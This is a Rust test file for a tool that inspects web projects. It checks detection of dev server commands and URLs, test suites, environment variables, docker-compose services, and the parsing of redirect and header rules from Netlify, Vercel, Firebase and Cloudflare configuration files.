        expect("npm run dev", "http://localhost:5173/")
    );
    assert_eq!(
        dev(&[("package.json", &vite("{}"))]),
        expect("npx vite dev", "http://localhost:5173/")
    );
    assert_eq!(
        dev(&[
            ("package.json", &vite(r#"{"start":"vite --port 4000"}"#)),
            (
                "vite.config.ts",
                "export default { base: '/app/', server: { port: 3001 } }"
            ),
        ]),
        expect("npm run start", "http://localhost:4000/app/")
    );
    let config = |port: &str| {
        dev(&[
            ("package.json", &vite(r#"{"dev":"vite"}"#)),
            (
                "vite.config.ts",
                &format!("const p = 3001; export default {{ server: {{ port: {port} }} }}"),
            ),
        ])
        .1
    };
    assert_eq!(config("3002"), "http://localhost:3002/");
    assert_eq!(config("Number(process.env.PORT)"), "");
    // `next start` is the server of production.
    assert_eq!(
        dev(&[(
            "package.json",
            r#"{"scripts":{"start":"next start","develop":"next dev -p 3100"},"dependencies":{"next":"16"}}"#
        )]),
        expect("npm run develop", "http://localhost:3100/")
    );
    // Its own server.
    assert_eq!(
        dev(&[("package.json", &vite(r#"{"dev":"node server.js"}"#))]),
        expect("npm run dev", "")
    );
    assert_eq!(
        dev(&[
            ("hugo.toml", "baseURL = 'https://a.example/blog/'"),
            ("content/a.md", "")
        ])
        .0,
        "hugo server"
    );
    assert_eq!(
        dev(&[
            ("package.json", r#"{"workspaces":["apps/*"]}"#),
            (
                "apps/web/package.json",
                &vite(r#"{"dev":"vite","build":"vite build"}"#)
            ),
        ])
        .0,
        "cd apps/web && npm run dev"
    );
    assert_eq!(site(&[("index.html", "")]).dev, None);
}

#[test]
fn test_suites() {
    let tests = |json: &str| -> Vec<(String, String)> {
        let d = site(&[("package.json", json), ("index.html", "")]);
        d.tests.into_iter().map(|t| (t.id, t.command)).collect()
    };
    let expect = |id: &str, command: &str| (id.to_string(), command.to_string());
    assert_eq!(
        tests(
            r#"{"scripts":{"test":"vitest","test:run":"vitest run","test:watch":"vitest run --watch","e2e":"playwright test"},
            "devDependencies":{"vite":"8","vitest":"4","@playwright/test":"1"}}"#
        ),
        [
            expect("vitest", "npm run test:run"),
            expect("playwright", "npm run e2e")
        ]
    );
    // `vitest` alone waits for changes.
    assert_eq!(
        tests(r#"{"scripts":{"test":"vitest"},"devDependencies":{"vite":"8","vitest":"4"}}"#),
        [expect("vitest", "npx vitest run")]
    );
    assert_eq!(
        tests(r#"{"scripts":{"test":"node --test"},"devDependencies":{"vite":"8"}}"#),
        [expect("node", "npm run test")]
    );
    assert!(tests(r#"{"scripts":{"test":"echo \"Error: no test specified\" && exit 1"},"devDependencies":{"vite":"8"}}"#).is_empty());
    // Those of the whole repository.
    let d = site(&[
        (
            "package.json",
            r#"{"workspaces":["apps/*"],"devDependencies":{"@playwright/test":"1"}}"#,
        ),
        (
            "apps/web/package.json",
            r#"{"scripts":{"build":"vite build","test":"vitest run"},"devDependencies":{"vite":"8","vitest":"4"}}"#,
        ),
    ]);
    let commands: Vec<&str> = d.tests.iter().map(|t| t.command.as_str()).collect();
    assert_eq!(
        commands,
        ["cd apps/web && npm run test", "npx playwright test"]
    );
    assert_eq!(
        d.tests[1].setup_command.as_deref(),
        Some("npx playwright install")
    );
}

#[test]
fn environment_variables() {
    let d = site(&[
        ("package.json", r#"{"devDependencies":{"vite":"8"}}"#),
        (
            ".env.example",
            "# Keys\nexport VITE_API=https://api.example\nVITE_KEY=\nVITE_ID='' # yours\nnot a line\n",
        ),
        (".env", "VITE_SECRET=hunter2"),
    ]);
    let env: Vec<_> = d
        .env
        .iter()
        .map(|v| (v.name.as_str(), v.has_example))
        .collect();
    assert_eq!(
        env,
        [("VITE_API", true), ("VITE_KEY", false), ("VITE_ID", false)]
    );
    let json = serde_json::to_string(&d).unwrap();
    assert!(!json.contains("api.example") && !json.contains("hunter2"));
}

#[test]
fn the_fix_of_a_warning() {
    let d = site(&[
        ("package.json", r#"{"dependencies":{"next":"16"}}"#),
        ("next.config.mjs", "export default {}"),
        ("pnpm-lock.yaml", "lockfileVersion: '9.0'"),
    ]);
    let fix = d.warnings[0].fix.as_ref().unwrap();
    assert_eq!(fix.file.as_deref(), Some("next.config.mjs"));
    assert_eq!(fix.code.as_deref(), Some("output: 'export'"));
    let d = site(&[
        (
            "package.json",
            r#"{"devDependencies":{"@sveltejs/kit":"3"}}"#,
        ),
        ("pnpm-lock.yaml", "lockfileVersion: '9.0'"),
    ]);
    let fix = d.warnings[0].fix.as_ref().unwrap();
    assert_eq!(
        fix.command.as_deref(),
        Some("pnpm add -D @sveltejs/adapter-static")
    );
}

#[test]
fn where_values_come_from() {
    let d = site(&[
        (
            "package.json",
            r#"{"scripts":{"build":"vite build"},"devDependencies":{"vite":"8"}}"#,
        ),
        ("package-lock.json", "{}"),
        (
            "vite.config.ts",
            "export default { build: { outDir: 'www' } }",
        ),
        (".nvmrc", "22"),
    ]);
    let sources: Vec<_> = d
        .sources
        .iter()
        .map(|(k, v)| (k.as_str(), v.as_str()))
        .collect();
    assert_eq!(
        sources,
        [
            ("buildCommand", "package.json"),
            ("installCommand", "package-lock.json"),
            ("nodeVersion", ".nvmrc"),
            ("outputDir", "vite.config.ts"),
        ]
    );
}

#[test]
fn github_pages_workflows() {
    let vite = r#"{"scripts":{"build":"node build.js"},"devDependencies":{"esbuild":"0"}}"#;
    let out = |workflow: &str| {
        let d = site(&[
            ("package.json", vite),
            ("index.html", ""),
            (".github/workflows/pages.yml", workflow),
        ]);
        (d.output_dir, d.hosting_file)
    };
    let (output, file) = out(
        "jobs:\n  build:\n    steps:\n      - uses: actions/checkout@v6\n        with:\n          path: other\n      - name: Upload\n        uses: actions/upload-pages-artifact@v4\n        with:\n          path: ./public_html\n",
    );
    assert_eq!(output.as_deref(), Some("public_html"));
    assert_eq!(file.as_deref(), Some(".github/workflows/pages.yml"));
    // Computed, or the whole repository.
    for path in ["${{ env.OUT }}", "."] {
        let (_, file) = out(&format!(
            "steps:\n  - uses: peaceiris/actions-gh-pages@v4\n    with:\n      publish_dir: {path}\n"
        ));
        assert_eq!(file, None);
    }
}

#[test]
fn services_beside_the_site() {
    let app = r#"{"scripts":{"build":"vite build"},"devDependencies":{"vite":"8"}}"#;
    let compose = "\
services:
  web:
    build: .
    ports: ['3000:3000']
  api:
    build: { context: ./server }
    ports:
      - 127.0.0.1:4000:4000/tcp
  db:
    image: postgres:${PG_VERSION:-18}
    ports: [\"${DB_PORT:-5433}:5432\"]
    environment:
      POSTGRES_PASSWORD: hunter2
  cache:
    image: redis
    ports: ['6379']
  admin:
    image: adminer
    profiles: [tools]
";
    let d = site(&[("package.json", app), ("docker-compose.yml", compose)]);
    let found: Vec<_> = d
        .services
        .iter()
        .map(|s| (s.name.as_str(), s.image.as_deref(), s.port))
        .collect();
    assert_eq!(
        found,
        [
            ("api", None, Some(4000)),
            ("cache", Some("redis"), None),
            ("db", Some("postgres:18"), Some(5433)),
        ]
    );
    assert_eq!(d.services[2].command, "docker compose up -d db");
    assert!(!serde_json::to_string(&d).unwrap().contains("hunter2"));

    // Above the project: `web` is another Dockerfile's, `site` is this one.
    let compose = "\
services:
  site: { build: ./site }
  back: { build: { context: ., dockerfile: back/Dockerfile } }
";
    let d = site(&[
        ("site/package.json", app),
        ("back/main.py", ""),
        ("compose.yaml", compose),
    ]);
    let commands: Vec<&str> = d.services.iter().map(|s| s.command.as_str()).collect();
    assert_eq!(commands, ["docker compose -f ../compose.yaml up -d back"]);
}

fn rules(files: &[(&str, &str)]) -> (Vec<String>, Vec<String>, bool) {
    let mut files = files.to_vec();
    files.push((
        "package.json",
        r#"{"scripts":{"build":"vite build"},"devDependencies":{"vite":"8"}}"#,
    ));
    let d = site(&files);
    let force = |f: bool| if f { "!" } else { "" };
    let redirects = d.redirects.iter();
    let headers = d.headers.iter();
    (
        redirects
            .map(|r| format!("{} {} {}{}", r.from, r.to, r.status, force(r.force)))
            .collect(),
        headers
            .map(|h| {
                let values = h.values.iter().map(|(n, v)| format!("{n}: {v}"));
                format!("{} {}", h.path, values.collect::<Vec<_>>().join(" | "))
            })
            .collect(),
        codes(&d).contains(&WarningCode::RuleIgnored),
    )
}

#[test]
fn rules_of_netlify_and_cloudflare() {
    let redirects = "\
# Old blog
/blog/*  /news/:splat          # moved
/old     /new            302!
/fr/*    /fr/:splat      301   Country=fr
/shop    id=:id  /p/:id  301
/fn/*    /.netlify/functions/:splat 200
/*       /index.html     200
";
    let headers = "\
/assets/*
  Cache-Control: public
  cache: a:b
/*
  X-Robots-Tag: noindex
  X-Robots-Tag: nofollow
/private/*
  Basic-Auth: laura:hunter2
";
    let toml = r#"
[[redirects]]
  from = "/api/*"
  to = "https://api.example.com/:splat"
  status = 200
  force = true
[[redirects]]
  from = "/x"
  to = "/y"
  conditions = { Language = ["fr"] }
[[headers]]
  for = "/*.js"
  [headers.values]
    Content-Security-Policy = """
      default-src 'self';
      img-src *"""
"#;
    let (found, said, ignored) = rules(&[
        ("public/_redirects", redirects),
        ("public/_headers", headers),
        ("netlify.toml", toml),
    ]);
    assert_eq!(
        found,
        [
            "/blog/* /news/:splat 301",
            "/old /new 302!",
            "/* /index.html 200",
            "/api/* https://api.example.com/:splat 200!",
        ]
    );
    assert_eq!(
        said,
        [
            "/assets/* Cache-Control: public | cache: a:b",
            "/* X-Robots-Tag: noindex, nofollow",
            "/*.js Content-Security-Policy: default-src 'self'; img-src *",
        ]
    );
    assert!(ignored);

    let wrangler =
        r#"{ "assets": { "directory": "dist", "not_found_handling": "single-page-application" } }"#;
    let (found, _, ignored) =
        rules(&[("wrangler.jsonc", wrangler), ("public/_redirects", "/a /b")]);
    assert_eq!(found, ["/a /b 301!", "/* /index.html 200"]);
    assert!(!ignored);
}

#[test]
fn rules_of_vercel() {
    let vercel = r#"{
        "redirects": [
            { "source": "/blog/:slug", "destination": "/news/:slug", "permanent": false },
            { "source": "/docs/:path*", "destination": "https://docs.example.com:8080/:path*" },
            { "source": "/(fr|en)/about", "destination": "/$1/team", "statusCode": 301 },
            { "source": "/u/:id(\\d+)", "destination": "/user/:id" },
            { "source": "/me", "destination": "/login", "missing": [{ "type": "cookie", "key": "s" }] }
        ],
        "rewrites": [
            { "source": "/((?!api/).*)", "destination": "/index.html" },
            { "source": "/(.*)", "destination": "/index.html" }
        ],
        "headers": [
            { "source": "/(.*)\\.(js|css)", "headers": [{ "key": "Cache-Control", "value": "immutable" }] }
        ]
    }"#;
    let (found, said, ignored) = rules(&[("vercel.json", vercel)]);
    assert_eq!(
        found,
        [
            "/blog/:slug /news/:slug 307!",
            "/docs/* https://docs.example.com:8080/:splat 308!",
            "/fr/about /fr/team 301!",
            "/en/about /en/team 301!",
            "/* /index.html 200",
        ]
    );
    assert_eq!(
        said,
        [
            "/*.js Cache-Control: immutable",
            "/*.css Cache-Control: immutable"
        ]
    );
    assert!(ignored);
}

#[test]
fn rules_of_firebase() {
    let firebase = r#"{ "hosting": {
        "public": "dist",
        "redirects": [
            { "source": "/foo{,/**}", "destination": "/bar", "type": 302 },
            { "source": "/old/:rest*", "destination": "/new/:rest", "type": 301 },
            { "regex": "/a(b)?", "destination": "/c", "type": 301 }
        ],
        "rewrites": [
            { "source": "/api/**", "function": "api" },
            { "source": "**", "destination": "/index.html" }
        ],
        "headers": [
            { "source": "**/*.@(jpg|png)", "headers": [{ "key": "Cache-Control", "value": "max-age=7200" }] }
        ]
    } }"#;
    let (found, said, ignored) = rules(&[("firebase.json", firebase)]);
    assert_eq!(
        found,
        [
            "/foo /bar 302!",
            "/foo/* /bar 302!",
            "/old/* /new/:splat 301!",
            "/* /index.html 200",
        ]
    );
    assert_eq!(
        said,
        [
            "/*.jpg Cache-Control: max-age=7200",
            "/*.png Cache-Control: max-age=7200"
        ]
    );
    assert!(ignored);
}

#[test]
fn broken_rules_end() {
    for source in [
        "/:",
        "/(",
        "/((",
        "/:a(",
        "/a)",
        "/\\\\",
        "{",
        "{,",
        "@(",
        "/{a,b}{a,b}{a,b}{a,b}{a,b}{a,b}{a,b}",
        "é/:é",
        "/$",
        "/:a:b*",
    ] {
        for to in ["/", "/:", "/$", "/$1", "/:é", ":"] {
            let rule = format!(r#"[{{ "source": "{source}", "destination": "{to}" }}]"#);
            let vercel = format!(r#"{{ "redirects": {rule}, "rewrites": {rule} }}"#);
            let firebase = format!(r#"{{ "hosting": {{ "redirects": {rule} }} }}"#);
            rules(&[("vercel.json", &vercel)]);
            rules(&[("firebase.json", &firebase)]);
        }
    }
    rules(&[
        ("_redirects", "/\n/ /\n/a /b c\n é"),
        ("_headers", " a\n/\n :\n"),
    ]);
}
